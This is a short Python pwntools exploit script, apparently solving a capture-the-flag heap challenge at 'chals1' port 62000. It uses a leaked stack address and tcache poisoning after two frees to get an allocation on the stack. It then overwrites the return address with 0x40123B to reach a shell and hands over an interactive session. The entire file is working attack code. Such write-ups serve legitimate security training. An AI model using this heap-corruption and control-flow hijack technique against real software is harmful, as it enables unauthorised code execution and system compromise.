from pwn import *


def create1(size):
    r.sendlineafter(b"# ", b'1')
    r.sendlineafter(b"size:\n", str(size).encode())

def delete(idx):
    r.sendlineafter(b"# ", b'5')
    r.sendlineafter(b"idx:\n", str(idx).encode())

def set_info(idx, data):
    r.sendlineafter(b"# ", b'4')
    r.sendlineafter(b"idx:\n", str(idx).encode())
    r.sendlineafter(b"str:\n", data)


r = remote("chals1", 62000)

r.recvuntil(b'gift: ')
stack_var = int(r.recvline(), 16)
print("stack: ", hex(stack_var))

create1(0x60)   # idx = 0
create1(0x60)   # idx = 1

delete(0)
delete(1)

set_info(1, p64(stack_var))

create1(0x60)   # idx = 2
create1(0x60)   # idx = 3

payload = b'A'*16 # size(stack_var) + saved RBP
shell_addr = 0x40123B
set_info(3, payload + p64(shell_addr))

r.sendlineafter(b'#', b'6')

r.interactive()